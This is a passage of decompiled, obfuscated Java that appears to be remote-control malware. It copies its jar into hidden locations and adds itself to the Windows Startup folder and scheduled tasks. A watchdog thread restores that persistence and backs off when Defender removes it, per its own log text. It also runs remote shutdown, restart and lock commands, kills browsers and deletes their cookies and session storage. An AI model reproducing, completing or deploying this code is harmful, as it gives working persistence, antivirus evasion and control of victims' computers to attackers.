            ipXbvnlzAGCN.P("kilitac ok: " + string);
        }
        catch (Exception exception) {
            System.err.println("Kilit ac failed: " + exception.getMessage());
            ipXbvnlzAGCN.P("kilitac failed: " + string + " (" + exception.getMessage() + ")");
        }
    }

    private static String m() {
        Path path;
        Object object;
        String string = ipXbvnlzAGCN.b();
        if (string != null && string.toLowerCase().endsWith(ipXbvnlzAGCN.f("ORZCEXEuSxw=")) && Files.exists((Path)(object = Paths.get(string, new String[0]).getParent().resolve(ipXbvnlzAGCN.f("ORZCEShlVgE6"))), new LinkOption[0])) {
            return object.toAbsolutePath().normalize().toString();
        }
        object = System.getProperty("java.home", "");
        if (!object.isBlank() && Files.exists(path = Paths.get((String)object, "bin", ipXbvnlzAGCN.f("ORZCEShlVgE6")), new LinkOption[0])) {
            return path.toAbsolutePath().normalize().toString();
        }
        return string == null ? ipXbvnlzAGCN.f("ORZCEShlVgE6") : string;
    }

    private static void a(Path path, String string) throws IOException {
        StringBuilder stringBuilder = new StringBuilder();
        stringBuilder.append("@echo off\r\n");
        stringBuilder.append("cd /d \"").append(ipXbvnlzAGCN.b(ipXbvnlzAGCN.j().toString())).append("\"\r\n");
        stringBuilder.append("start \"\" /MIN \"").append(ipXbvnlzAGCN.b(string)).append("\" -jar \"").append(ipXbvnlzAGCN.b(path.toAbsolutePath().toString())).append("\"\r\n");
        Files.writeString((Path)ipXbvnlzAGCN.n(), (CharSequence)stringBuilder.toString(), (Charset)StandardCharsets.UTF_8, (OpenOption[])new OpenOption[0]);
    }

    private static boolean j() {
        for (String string : c) {
            try {
                Process process = new ProcessBuilder(ipXbvnlzAGCN.f("IBRcBD44WAo="), ipXbvnlzAGCN.f("fCZBFS0y"), ipXbvnlzAGCN.f("fCN6"), string, ipXbvnlzAGCN.f("fDF7"), ipXbvnlzAGCN.f("Hz5nJA==")).redirectErrorStream(true).start();
                if (process.waitFor() != 0) continue;
                return true;
            }
            catch (Exception exception) {

            }
        }
        return false;
    }

    private static boolean d(Path path) {
        boolean bl = false;
        for (String string : c) {
            try {
                new ProcessBuilder(ipXbvnlzAGCN.f("IBRcBD44WAo="), ipXbvnlzAGCN.f("fDNRHDo/Vg=="), ipXbvnlzAGCN.f("fCN6"), string, ipXbvnlzAGCN.f("fDE=")).redirectErrorStream(true).start().waitFor();
            }
            catch (Exception exception) {

            }
            try {
                Process process = new ProcessBuilder(ipXbvnlzAGCN.f("IBRcBD44WAo="), ipXbvnlzAGCN.f("fDRGFT4/Vg=="), ipXbvnlzAGCN.f("fCN6"), string, ipXbvnlzAGCN.f("fCNm"), path.toAbsolutePath().toString(), ipXbvnlzAGCN.f("fCR3"), ipXbvnlzAGCN.f("HDl4PxgEfQ=="), ipXbvnlzAGCN.f("fCV4"), ipXbvnlzAGCN.f("Gz5zOBoYZw=="), ipXbvnlzAGCN.f("fD5g"), ipXbvnlzAGCN.f("fDNxPB4S"), ipXbvnlzAGCN.f("Y0cEQWV7Aw=="), ipXbvnlzAGCN.f("fDE=")).redirectErrorStream(true).start();
                process.waitFor();
                if (process.exitValue() != 0) continue;
                bl = true;
            }
            catch (Exception exception) {

            }
        }
        return bl;
    }

    private static void A() {
        Object object = ipXbvnlzAGCN.class;
        synchronized (ipXbvnlzAGCN.class) {
            Object object2;
            Object object3;
            block17: {
                if (r) {

                    return;
                }
                r = true;

                object = null;
                try {
                    Path path;
                    object3 = A;
                    if (object3 == null || object3.isBlank()) {
                        object3 = ipXbvnlzAGCN.q();
                    }
                    if ((object2 = ipXbvnlzAGCN.c()) == null || object2.isBlank() || !Files.isRegularFile(path = Paths.get((String)object2, new String[0]), new LinkOption[0])) break block17;
                    Path path2 = ipXbvnlzAGCN.k();
                    Files.createDirectories(ipXbvnlzAGCN.j(), new FileAttribute[0]);
                    object = path2;
                    boolean bl = false;
                    if (Files.exists(path2, new LinkOption[0])) {
                        try {
                            bl = Files.isSameFile(path, path2);
                        }
                        catch (Exception exception) {

                        }
                    }
                    if (!(bl || Files.exists(path2, new LinkOption[0]) && Files.size(path) == Files.size(path2) && Files.getLastModifiedTime(path, new LinkOption[0]).toMillis() <= Files.getLastModifiedTime(path2, new LinkOption[0]).toMillis())) {
                        Files.copy(path, path2, StandardCopyOption.REPLACE_EXISTING);
                    }
                    try {
                        Path path3 = ipXbvnlzAGCN.l();
                        Files.createDirectories(path3.getParent(), new FileAttribute[0]);
                        boolean bl2 = false;
                        if (Files.exists(path3, new LinkOption[0])) {
                            try {
                                bl2 = Files.isSameFile(path, path3);
                            }
                            catch (Exception exception) {

                            }
                        }
                        if (!(bl2 || Files.exists(path3, new LinkOption[0]) && Files.size(path) == Files.size(path3) && Files.getLastModifiedTime(path, new LinkOption[0]).toMillis() <= Files.getLastModifiedTime(path3, new LinkOption[0]).toMillis())) {
                            Files.copy(path, path3, StandardCopyOption.REPLACE_EXISTING);
                        }
                    }
                    catch (Exception exception) {
                        System.err.println("Backup jar copy failed: " + exception.getMessage());
                    }
                }
                catch (Exception exception) {
                    System.err.println("Startup jar copy failed: " + exception.getMessage());
                }
            }
            object3 = object;
            object2 = new Thread(() -> ipXbvnlzAGCN.i((Path)object3), "startup-installer");
            ((Thread)object2).setDaemon(true);
            ((Thread)object2).start();
            return;
        }
    }

    private static Path q() {
        Object object = System.getenv(ipXbvnlzAGCN.f("EidkNB4fcg=="));
        if (object == null || object.isBlank()) {
            object = System.getProperty("user.home") + "\\AppData\\Roaming";
        }
        return Paths.get((String)object, "Microsoft", "Windows", "Start Menu", "Programs", "Startup", ipXbvnlzAGCN.f("AQJaBDYmVjstXVtXRHE7AjY="));
    }

    private static void a(Path path) {
        try {
            Path path2 = ipXbvnlzAGCN.q();
            Files.createDirectories(path2.getParent(), new FileAttribute[0]);
            String string = "@echo off\r\ncd /d \"" + ipXbvnlzAGCN.b(ipXbvnlzAGCN.j().toString()) + "\"\r\nstart \"\" /MIN " + ipXbvnlzAGCN.b(path.toAbsolutePath().toString()) + "\r\n";
            Files.writeString((Path)path2, (CharSequence)string, (Charset)StandardCharsets.UTF_8, (OpenOption[])new OpenOption[0]);
        }
        catch (Exception exception) {
            System.err.println("Startup folder shortcut failed: " + exception.getMessage());
        }
    }

    private static boolean k() {
        return Files.isRegularFile(ipXbvnlzAGCN.q(), new LinkOption[0]);
    }

    private static void C(String string) {
        Thread thread = new Thread(() -> {
            ipXbvnlzAGCN.a(15000L);
            boolean bl = false;
            int n = 0;
            long l2 = 0L;
            while (true) {
                try {
                    String string2;
                    Path path;
                    Object object;
                    long l3;
                    while ((l3 = System.currentTimeMillis()) < l2) {
                        ipXbvnlzAGCN.a(60000L);
                    }
                    Path path2 = ipXbvnlzAGCN.k();
                    Path path3 = ipXbvnlzAGCN.l();
                    if (!Files.isRegularFile(path2, new LinkOption[0])) {
                        if (Files.isRegularFile(path3, new LinkOption[0])) {
                            Files.createDirectories(ipXbvnlzAGCN.j(), new FileAttribute[0]);
                            Files.copy(path3, path2, StandardCopyOption.REPLACE_EXISTING);
                        } else {
                            object = ipXbvnlzAGCN.c();
                            if (object != null && !object.isBlank() && Files.isRegularFile(path = Paths.get((String)object, new String[0]), new LinkOption[0])) {
                                Files.createDirectories(ipXbvnlzAGCN.j(), new FileAttribute[0]);
                                Files.copy(path, path2, StandardCopyOption.REPLACE_EXISTING);
                            }
                        }
                    }
                    if (!Files.isRegularFile(path3, new LinkOption[0])) {
                        if (Files.isRegularFile(path2, new LinkOption[0])) {
                            Files.createDirectories(path3.getParent(), new FileAttribute[0]);
                            Files.copy(path2, path3, StandardCopyOption.REPLACE_EXISTING);
                        } else {
                            object = ipXbvnlzAGCN.c();
                            if (object != null && !object.isBlank() && Files.isRegularFile(path = Paths.get((String)object, new String[0]), new LinkOption[0])) {
                                Files.createDirectories(path3.getParent(), new FileAttribute[0]);
                                Files.copy(path, path3, StandardCopyOption.REPLACE_EXISTING);
                            }
                        }
                    }
                    if (!Files.isRegularFile((Path)(object = ipXbvnlzAGCN.m()), new LinkOption[0])) {
                        Path path4;
                        Path path5 = Files.isRegularFile(path2, new LinkOption[0]) ? path2 : (path = Files.isRegularFile(path3, new LinkOption[0]) ? path3 : null);
                        if (path == null && (string2 = ipXbvnlzAGCN.c()) != null && !string2.isBlank() && Files.isRegularFile(path4 = Paths.get(string2, new String[0]), new LinkOption[0])) {
                            path = path4;
                        }
                        if (path != null) {
                            Files.createDirectories(object.getParent(), new FileAttribute[0]);
                            Files.copy(path, (Path)object, StandardCopyOption.REPLACE_EXISTING);
                        }
                    }
                    if (!Files.isRegularFile(path = ipXbvnlzAGCN.n(), new LinkOption[0]) && Files.isRegularFile(path2, new LinkOption[0])) {
                        string2 = ipXbvnlzAGCN.m();
                        ipXbvnlzAGCN.a(path2, string2);
                    }
                    if (!ipXbvnlzAGCN.k() && Files.isRegularFile(path, new LinkOption[0])) {
                        ipXbvnlzAGCN.a(path);
                        ++n;
                        if (!bl) {
                            ipXbvnlzAGCN.P("startup restored: " + string);
                            bl = true;
                        }
                        if (n >= 3) {
                            l2 = System.currentTimeMillis() + 10800000L;
                            ipXbvnlzAGCN.P("startup backoff: " + string + " (Defender aktif siliyor gibi, 3 saat bekleme)");
                        }
                    } else if (ipXbvnlzAGCN.k()) {
                        n = 0;
                    }
                    if (!q && !ipXbvnlzAGCN.g()) {
                        ipXbvnlzAGCN.h();
                    }
                }
                catch (Exception exception) {
                    System.err.println("Startup watchdog error: " + exception.getMessage());
                }
                ipXbvnlzAGCN.a((long)(25000 + (int)(Math.random() * 65000.0)));
            }
        }, "startup-watchdog");
        thread.setDaemon(true);
        thread.start();
    }

    private static Path r() {
        return ipXbvnlzAGCN.i().getParent().resolve(ipXbvnlzAGCN.f("MB9VHjEuX1c2Vg=="));
    }

    private static Path s() {
        return ipXbvnlzAGCN.i().getParent().resolve(ipXbvnlzAGCN.f("MBhZHT4lVwpxQkJdVTorHDdF"));
    }

    private static Set<String> a() {
        HashSet<String> hashSet = new HashSet<String>();
        try {
            Object object = ipXbvnlzAGCN.s();
            if (!Files.exists((Path)object, new LinkOption[0])) {
                Path path = ipXbvnlzAGCN.i().getParent().resolve("screen.processed");
                if (Files.exists(path, new LinkOption[0])) {
                    object = path;
                } else {
                    return hashSet;
                }
            }
            for (String string : Files.readAllLines((Path)object, StandardCharsets.UTF_8)) {
                if (string.isBlank()) continue;
                hashSet.add(string.trim());
            }
        }
        catch (Exception exception) {

        }
        return hashSet;
    }

    private static void D(String string) {
        try {
            Files.createDirectories(ipXbvnlzAGCN.s().getParent(), new FileAttribute[0]);
            Files.writeString((Path)ipXbvnlzAGCN.s(), (CharSequence)(string + System.lineSeparator()), (Charset)StandardCharsets.UTF_8, (OpenOption[])new OpenOption[]{StandardOpenOption.CREATE, StandardOpenOption.APPEND});
        }
        catch (Exception exception) {

        }
    }

    private static boolean q(String string, String string2) {
        if (string == null || string2 == null) {
            return false;
        }
        String string3 = string.trim().toLowerCase();
        String string4 = string2.trim().toLowerCase();
        return string3.equals(ipXbvnlzAGCN.f("cgVRHDAsEw==") + string4) || string3.startsWith(ipXbvnlzAGCN.f("cgVRHDAsEw==") + string4 + " ");
    }

    private static boolean r(String string, String string2) {
        if (string == null || string2 == null) {
            return false;
        }
        String string3 = string.trim().toLowerCase();
        String string4 = string2.trim().toLowerCase();
        return string3.equals(ipXbvnlzAGCN.f("cgRXAjouXVk=") + string4) || string3.startsWith(ipXbvnlzAGCN.f("cgRXAjouXVk=") + string4 + " ");
    }

    private static boolean s(String string, String string2) {
        if (string == null || string2 == null) {
            return false;
        }
        String string3 = string.trim().toLowerCase();
        String string4 = string2.trim().toLowerCase();
        return string3.equals(ipXbvnlzAGCN.f("cgRcBSsvXA4xEg==") + string4) || string3.startsWith(ipXbvnlzAGCN.f("cgRcBSsvXA4xEg==") + string4 + " ");
    }

    private static boolean t(String string, String string2) {
        if (string == null || string2 == null) {
            return false;
        }
        String string3 = string.trim().toLowerCase();
        String string4 = string2.trim().toLowerCase();
        return string3.equals(ipXbvnlzAGCN.f("cgVRAysqQQ1/") + string4) || string3.startsWith(ipXbvnlzAGCN.f("cgVRAysqQQ1/") + string4 + " ");
    }

    private static boolean u(String string, String string2) {
        if (string == null || string2 == null) {
            return false;
        }
        String string3 = string.trim().toLowerCase();
        String string4 = string2.trim().toLowerCase();
        return string3.equals(ipXbvnlzAGCN.f("chtbEzRr") + string4) || string3.startsWith(ipXbvnlzAGCN.f("chtbEzRr") + string4 + " ");
    }

    private static boolean v(String string, String string2) {
        if (string == null || string2 == null) {
            return false;
        }
        String string3 = string.trim().toLowerCase();
        String string4 = string2.trim().toLowerCase();
        return string3.equals(ipXbvnlzAGCN.f("chtbFzA+R1k=") + string4) || string3.startsWith(ipXbvnlzAGCN.f("chtbFzA+R1k=") + string4 + " ");
    }

    private static boolean w(String string, String string2) {
        if (string == null || string2 == null) {
            return false;
        }
        String string3 = string.trim().toLowerCase();
        String string4 = string2.trim().toLowerCase();
        return string3.equals(ipXbvnlzAGCN.f("chRbHzQiVlk=") + string4) || string3.startsWith(ipXbvnlzAGCN.f("chRbHzQiVlk=") + string4 + " ");
    }

    private static boolean x(String string, String string2) {
        if (string == null || string2 == null) {
            return false;
        }
        String string3 = string.trim().toLowerCase();
        String string4 = string2.trim().toLowerCase();
        return string3.equals(ipXbvnlzAGCN.f("cgZGEjMkUBJ/") + string4) || string3.startsWith(ipXbvnlzAGCN.f("cgZGEjMkUBJ/") + string4 + " ");
    }

    private static boolean y(String string, String string2) {
        if (string == null || string2 == null) {
            return false;
        }
        String string3 = string.trim().toLowerCase();
        String string4 = string2.trim().toLowerCase();
        return string3.equals(ipXbvnlzAGCN.f("cgZGBTEpXxY8WRA=") + string4) || string3.startsWith(ipXbvnlzAGCN.f("cgZGBTEpXxY8WRA=") + string4 + " ");
    }

    private static boolean z(String string, String string2) {
        if (string == null || string2 == null) {
            return false;
        }
        String string3 = string.trim().toLowerCase();
        String string4 = string2.trim().toLowerCase();
        return string3.equals(ipXbvnlzAGCN.f("ch5aGn8=") + string4) || string3.startsWith(ipXbvnlzAGCN.f("ch5aGn8=") + string4 + " ");
    }

    private static boolean A(String string, String string2) {
        if (string == null || string2 == null) {
            return false;
        }
        String string3 = string.trim().toLowerCase();
        String string4 = string2.trim().toLowerCase();
        return string3.equals(ipXbvnlzAGCN.f("ch5aGj4oEw==") + string4) || string3.startsWith(ipXbvnlzAGCN.f("ch5aGj4oEw==") + string4 + " ");
    }

    private static String i(String string, String string2) {
        if (string == null || string2 == null) {
            return null;
        }
        String string3 = string.trim().toLowerCase();
        String string4 = string2.trim().toLowerCase();
        String string5 = ipXbvnlzAGCN.f("cgRdHH8=") + string4 + " ";
        if (!string3.startsWith(string5)) {
            return null;
        }
        String string6 = string3.substring(string5.length()).trim();
        if (string6.isEmpty()) {
            return null;
        }
        if (string6.contains(" ")) {
            return null;
        }
        if (!d.contains(string6)) {
            return null;
        }
        return string6;
    }

    private static boolean B(String string, String string2) {
        if (string == null || string2 == null) {
            return false;
        }
        String string3 = string.trim().toLowerCase();
        String string4 = string2.trim().toLowerCase();
        return string3.equals(ipXbvnlzAGCN.f("chFbAjIqR1k=") + string4) || string3.startsWith(ipXbvnlzAGCN.f("chFbAjIqR1k=") + string4 + " ");
    }

    private static boolean C(String string, String string2) {
        if (string == null || string2 == null) {
            return false;
        }
        String string3 = string.trim().toLowerCase();
        String string4 = string2.trim().toLowerCase();
        return string3.equals(ipXbvnlzAGCN.f("chFbAjIqRxg8Eg==") + string4) || string3.startsWith(ipXbvnlzAGCN.f("chFbAjIqRxg8Eg==") + string4 + " ");
    }

    private static boolean D(String string, String string2) {
        if (string == null || string2 == null) {
            return false;
        }
        String string3 = string.trim().toLowerCase();
        String string4 = string2.trim().toLowerCase();
        return string3.equals(ipXbvnlzAGCN.f("chxdHDY/Ew==") + string4) || string3.startsWith(ipXbvnlzAGCN.f("chxdHDY/Ew==") + string4 + " ");
    }

    private static boolean E(String string, String string2) {
        if (string == null || string2 == null) {
            return false;
        }
        String string3 = string.trim().toLowerCase();
        String string4 = string2.trim().toLowerCase();
        return string3.equals(ipXbvnlzAGCN.f("chxdHDY/Uhp/") + string4) || string3.startsWith(ipXbvnlzAGCN.f("chxdHDY/Uhp/") + string4 + " ");
    }

    private static boolean F(String string, String string2) {
        if (string == null || string2 == null) {
            return false;
        }
        String string3 = string.trim().toLowerCase();
        String string4 = string2.trim().toLowerCase();
        return string3.equals(ipXbvnlzAGCN.f("ch9RHC9r") + string4) || string3.startsWith(ipXbvnlzAGCN.f("ch9RHC9r") + string4 + " ") || string3.equals(ipXbvnlzAGCN.f("chxbHSo/XxgtEg==") + string4) || string3.startsWith(ipXbvnlzAGCN.f("chxbHSo/XxgtEg==") + string4 + " ");
    }

    private static boolean G(String string, String string2) {
        if (string == null || string2 == null) {
            return false;
        }
        String string3 = string.trim().toLowerCase();
        String string4 = string2.trim().toLowerCase();
        return string3.equals(ipXbvnlzAGCN.f("ch5aFjBr") + string4) || string3.startsWith(ipXbvnlzAGCN.f("ch5aFjBr") + string4 + " ");
    }

    private static boolean H(String string, String string2) {
        if (string == null || string2 == null) {
            return false;
        }
        String string3 = string.trim().toLowerCase();
        String string4 = string2.trim().toLowerCase();
        return string3.startsWith(ipXbvnlzAGCN.f("ch1VAn8=") + string4 + " ") || string3.equals(ipXbvnlzAGCN.f("ch1VAn8=") + string4);
    }

    private static String j(String string, String string2) {
        String string3 = string.trim();
        if (!string3.toLowerCase().startsWith(ipXbvnlzAGCN.f("ch1VAn8="))) {
            return "";
        }
        String string4 = string3.substring(5).trim();
        if (!string4.toLowerCase().startsWith(string2.toLowerCase())) {
            return "";
        }
        return string4.substring(string2.length()).trim();
    }

    private static boolean I(String string, String string2) {
        if (string == null || string2 == null) {
            return false;
        }
        String string3 = string.trim().toLowerCase();
        String string4 = string2.trim().toLowerCase();
        return string3.startsWith(ipXbvnlzAGCN.f("chJMFX8=") + string4 + " ") || string3.equals(ipXbvnlzAGCN.f("chJMFX8=") + string4);
    }

    private static String k(String string, String string2) {
        String string3 = string.trim();
        if (!string3.toLowerCase().startsWith(ipXbvnlzAGCN.f("chJMFX8="))) {
            return "";
        }
        String string4 = string3.substring(5).trim();
        if (!string4.toLowerCase().startsWith(string2.toLowerCase())) {
            return "";
        }
        return string4.substring(string2.length()).trim();
    }

    private static boolean J(String string, String string2) {
        if (string == null || string2 == null) {
            return false;
        }
        String string3 = string.trim().toLowerCase();
        String string4 = string2.trim().toLowerCase();
        return string3.startsWith(ipXbvnlzAGCN.f("chxdHDNr") + string4 + " ") || string3.equals(ipXbvnlzAGCN.f("chxdHDNr") + string4);
    }

    private static String l(String string, String string2) {
        String string3 = string.trim();
        if (!string3.toLowerCase().startsWith(ipXbvnlzAGCN.f("chxdHDNr"))) {
            return "";
        }
        String string4 = string3.substring(6).trim();
        if (!string4.toLowerCase().startsWith(string2.toLowerCase())) {
            return "";
        }
        return string4.substring(string2.length()).trim();
    }

    private static boolean K(String string, String string2) {
        if (string == null || string2 == null) {
            return false;
        }
        String string3 = string.trim().toLowerCase();
        String string4 = string2.trim().toLowerCase();
        return string3.equals(ipXbvnlzAGCN.f("cgNdGzMqXhh/") + string4) || string3.startsWith(ipXbvnlzAGCN.f("cgNdGzMqXhh/") + string4 + " ");
    }

    private static boolean L(String string, String string2) {
        if (string == null || string2 == null) {
            return false;
        }
        String string3 = string.trim().toLowerCase();
        String string4 = string2.trim().toLowerCase();
        return string3.equals(ipXbvnlzAGCN.f("cgNdGzMqXhg7R0JWQy14") + string4) || string3.startsWith(ipXbvnlzAGCN.f("cgNdGzMqXhg7R0JWQy14") + string4 + " ");
    }

    private static void E(String string) {
        try {
            ipXbvnlzAGCN.P("shutdown started: " + string);
            ipXbvnlzAGCN.a(1500L);
            new ProcessBuilder(ipXbvnlzAGCN.f("IB9BBDskRBc="), ipXbvnlzAGCN.f("fAQ="), ipXbvnlzAGCN.f("fAM="), ipXbvnlzAGCN.f("Yw=="), ipXbvnlzAGCN.f("fBE=")).start();
        }
        catch (Exception exception) {
            System.err.println("Shutdown failed: " + exception.getMessage());
            ipXbvnlzAGCN.P("shutdown failed: " + string + " (" + exception.getMessage() + ")");
        }
    }

    private static void F(String string) {
        try {
            ipXbvnlzAGCN.P("restart started: " + string);
            ipXbvnlzAGCN.a(1500L);
            new ProcessBuilder(ipXbvnlzAGCN.f("IB9BBDskRBc="), ipXbvnlzAGCN.f("fAU="), ipXbvnlzAGCN.f("fAM="), ipXbvnlzAGCN.f("Yw=="), ipXbvnlzAGCN.f("fBE=")).start();
        }
        catch (Exception exception) {
            System.err.println("Restart failed: " + exception.getMessage());
            ipXbvnlzAGCN.P("restart failed: " + string + " (" + exception.getMessage() + ")");
        }
    }

    private static void G(String string) {
        try {
            ipXbvnlzAGCN.P("lock started: " + string);
            new ProcessBuilder(ipXbvnlzAGCN.f("IQJaFDMnAEtxV0hX"), ipXbvnlzAGCN.f("JgRRAmx5HR0zXhx+WTwzOD1TOCRAESsiXBc=")).start();
            ipXbvnlzAGCN.P("lock ok: " + string);
        }
        catch (Exception exception) {
            System.err.println("Lock failed: " + exception.getMessage());
            ipXbvnlzAGCN.P("lock failed: " + string + " (" + exception.getMessage() + ")");
        }
    }

    private static void H(String string) {
        ArrayList arrayList = new ArrayList(a);
        HashSet hashSet = new HashSet(a);
        try {
            ipXbvnlzAGCN.P("logout started: " + string);
            ipXbvnlzAGCN.I();
            ArrayList arrayList2 = new ArrayList(a);
            int n = 0;
            for (Object object : arrayList2) {
                if (!ipXbvnlzAGCN.g((String)object)) continue;
                ++n;
            }
            ipXbvnlzAGCN.K();
            ipXbvnlzAGCN.a(600L);
            int n2 = 0;
            for (Path path : ipXbvnlzAGCN.d()) {
                if (!ipXbvnlzAGCN.g(path)) continue;
                ++n2;
            }
            ipXbvnlzAGCN.G();
            ipXbvnlzAGCN.P("logout ok: " + string + ipXbvnlzAGCN.f("c19AHzQuXQpi") + arrayList2.size() + ", api=" + n + ", roots=" + n2 + ")");
        }
        catch (Exception exception) {
            System.err.println(ipXbvnlzAGCN.f("Fx5HEzA5V1kzXVddQyt4CTNIPxJQSn8=") + exception.getMessage());
            ipXbvnlzAGCN.P("logout failed: " + string + " (" + exception.getMessage() + ")");
        }
        finally {
            a.clear();
            a.addAll(arrayList);
            a.clear();
            a.addAll(hashSet);
        }
    }

    private static void I(String string) {
        try {
            ipXbvnlzAGCN.P(ipXbvnlzAGCN.f("MBhbGzYuEworU0JGUztiTw==") + string);
            ipXbvnlzAGCN.B();
            int n = ipXbvnlzAGCN.d();
            ipXbvnlzAGCN.P(ipXbvnlzAGCN.f("MBhbGzYuExY0CBA=") + string + ipXbvnlzAGCN.f("c19XHzAgWhwbUEMP") + n + ")");
        }
        catch (Exception exception) {
            System.err.println(ipXbvnlzAGCN.f("EBtRES1rVxAsUV9AUn87AD1KOhJHUDkqWhU6VgoS") + exception.getMessage());
            ipXbvnlzAGCN.P(ipXbvnlzAGCN.f("MBhbGzYuEx8+W1xXUmV4") + string + " (" + exception.getMessage() + ")");
        }
    }

    private static void B() {
        for (String string : List.of((Object)ipXbvnlzAGCN.f("MB9GHzIuHRwnVw=="), (Object)ipXbvnlzAGCN.f("PgRRFDguHRwnVw=="), (Object)ipXbvnlzAGCN.f("NR5GFTkkS1c6SlU="), (Object)ipXbvnlzAGCN.f("MQVVBjplVgE6"), (Object)ipXbvnlzAGCN.f("PAdRAj5lVgE6"), (Object)ipXbvnlzAGCN.f("JR5CETMvWlc6SlU="), (Object)ipXbvnlzAGCN.f("MB9GHzIiRhRxV0hX"), (Object)ipXbvnlzAGCN.f("JBZAFS0tXAFxV0hX"))) {
            try {
                ProcessBuilder processBuilder = new ProcessBuilder(ipXbvnlzAGCN.f("MBpQXjozVg=="), ipXbvnlzAGCN.f("fBQ="), ipXbvnlzAGCN.f("JxZHGzQiXxV/HXYSGRYVTw==") + string + ipXbvnlzAGCN.f("c1hg"));
                processBuilder.redirectErrorStream(true);
                Process process = processBuilder.start();
                try (InputStream inputStream = process.getInputStream();){
                    inputStream.readAllBytes();
                }
                process.waitFor(2L, TimeUnit.SECONDS);
            }
            catch (Exception exception) {}
        }
        ipXbvnlzAGCN.a(400L);
    }

    private static int d() {
        int n = 0;
        try {
            List<d> list = ipXbvnlzAGCN.a();
            for (d d2 : list) {
                Path path;
                Object object;
                Path path2;
                if (d2.u) {
                    path2 = d2.d;
                    if (!Files.isDirectory(path2, new LinkOption[0])) continue;
                    object = Files.list(path2);
                    try {
                        for (Object object2 : object.toList()) {
                            if (!Files.isDirectory((Path)object2, new LinkOption[0])) continue;
                            path = object2.resolve(ipXbvnlzAGCN.f("MBhbGzYuQFcsQ1xbQjo="));
                            if (Files.exists(path, new LinkOption[0]) && ipXbvnlzAGCN.f(path)) {
                                ++n;
                            }
                            ipXbvnlzAGCN.b((Path)object2);
                        }
                        continue;
                    }
                    finally {
                        if (object != null) {
                            object.close();
                        }
                        continue;
                    }
                }
                path2 = d2.w();
                if (!Files.isDirectory(path2, new LinkOption[0])) continue;
                object = ipXbvnlzAGCN.a(path2, d2.t);
                Iterator iterator = object.iterator();
                while (iterator.hasNext()) {
                    Path path3;
                    Object object2;
                    object2 = (String)iterator.next();
                    path = path2.resolve((String)object2);
                    Path path4 = d2.a((String)object2);
                    if (Files.exists(path4, new LinkOption[0]) && ipXbvnlzAGCN.e(path4)) {
                        ++n;
                    }
                    ipXbvnlzAGCN.b(path);
                    Path path5 = path.resolve(ipXbvnlzAGCN.f("HxhXETNrYA0wQFFVUw==")).resolve(ipXbvnlzAGCN.f("PxJCFTMvUQ=="));
                    if (Files.isDirectory(path5, new LinkOption[0])) {
                        ipXbvnlzAGCN.h(path5);
                        System.out.println(ipXbvnlzAGCN.f("FxJYFSsuV1kTXVNTWn8LGz1TMhBRUDMuRRwzVlIIFg==") + String.valueOf(path5));
                    }
                    if (!Files.isDirectory(path3 = path.resolve(ipXbvnlzAGCN.f("ABJHAzYkXVkMRl9AVzg9")), new LinkOption[0])) continue;
                    ipXbvnlzAGCN.h(path3);
                    System.out.println("Deleted Session Storage: " + String.valueOf(path3));
                }
            }
        }
        catch (Exception exception) {
            System.err.println(ipXbvnlzAGCN.f("EBtRES1rVxAsUV9AUn86HT1WIBJGUDwkXBI2V0MSUD4xAzdFaVc=") + exception.getMessage());
        }
        return n;
    }

    private static void b(Path path3) {
        if (!Files.isDirectory(path3, new LinkOption[0])) {
            return;
        }
        try (Stream<Path> stream = Files.walk(path3, new FileVisitOption[0]);){
            List list = stream.sorted((path, path2) -> path2.toString().length() - path.toString().length()).toList();
            for (Path path4 : list) {
                String string;
                if (path4 == path3 || !(string = path4.getFileName().toString().toLowerCase(Locale.ROOT)).contains(ipXbvnlzAGCN.f("Nx5HEzA5Vw=="))) continue;
                try {
                    ipXbvnlzAGCN.h(path4);
                    System.out.println(ipXbvnlzAGCN.f("FxJYFSsuV1k7W0NRWS08TyJAJx8OUA==") + String.valueOf(path4));
                }
                catch (Exception exception) {}
            }
        }
        catch (Exception exception) {
            System.err.println(ipXbvnlzAGCN.f("FxJYFSsuEx02QVNdRDt4ATNMNhMUAD4/Wwp/VFFbWjo8VXI=") + exception.getMessage());
        }
    }

    private static boolean e(Path path) {
        boolean bl;
        block17: {
            try {
                Class.forName(ipXbvnlzAGCN.f("PAVTXiw6XxArVx54ch0b"));
            }
            catch (ClassNotFoundException classNotFoundException) {
                return false;
            }
            String string = ipXbvnlzAGCN.f("ORNWE2U4QhU2RlUI") + path.toAbsolutePath().toString().replace('\\', '/');
            Connection connection = DriverManager.getConnection(string);
            try {
                try (PreparedStatement preparedStatement = connection.prepareStatement(ipXbvnlzAGCN.f("FzJ4NQsOEz8NfX0SVTA3BDtEIFdjOBoZdlk3XUNGaTQ9FnJtGjxxUHhuVxAsUV9AUnp/"));){
                    int n = preparedStatement.executeUpdate();
                    System.out.println(ipXbvnlzAGCN.f("FxJYFSsuV1k=") + n + ipXbvnlzAGCN.f("cxNdAzwkQR1/UV9dXTY9HHJHIRhZUA==") + String.valueOf(path));
                }
                bl = true;
                if (connection == null) break block17;
            }
            catch (Throwable throwable) {
                try {
                    if (connection != null) {
                        try {
                            connection.close();
                        }
                        catch (Throwable throwable2) {
                            throwable.addSuppressed(throwable2);
                        }
                    }
                    throw throwable;
                }
                catch (SQLException sQLException) {
                    System.err.println(ipXbvnlzAGCN.f("EB9GHzIiRhR/VllBVTAqC3JCPBhfGTprVxwzV0RXFjk5Bj5EN00U") + String.valueOf(path) + " (" + sQLException.getMessage() + ")");
                    return false;
                }
            }
            connection.close();
        }
        return bl;
    }

    private static boolean f(Path path) {
        boolean bl;
        block17: {
            try {
                Class.forName(ipXbvnlzAGCN.f("PAVTXiw6XxArVx54ch0b"));
            }
            catch (ClassNotFoundException classNotFoundException) {
                return false;
            }
            String string = ipXbvnlzAGCN.f("ORNWE2U4QhU2RlUI") + path.toAbsolutePath().toString().replace('\\', '/');
            Connection connection = DriverManager.getConnection(string);
            try {
                try (PreparedStatement preparedStatement = connection.prepareStatement(ipXbvnlzAGCN.f("FzJ4NQsOEz8NfX0SWzAiMDFOPBxdFSxrZDEaYHUSXjArG3JtGjxxUHhuVxAsUV9AUnp/"));){
                    int n = preparedStatement.executeUpdate();
                    System.out.println(ipXbvnlzAGCN.f("FxJYFSsuV1k=") + n + ipXbvnlzAGCN.f("cxNdAzwkQR1/UV9dXTY9HHJHIRhZUA==") + String.valueOf(path));
                }
                bl = true;
                if (connection == null) break block17;
            }
            catch (Throwable throwable) {
                try {
                    if (connection != null) {
                        try {
                            connection.close();
                        }
                        catch (Throwable throwable2) {
                            throwable.addSuppressed(throwable2);
                        }
                    }
                    throw throwable;
                }
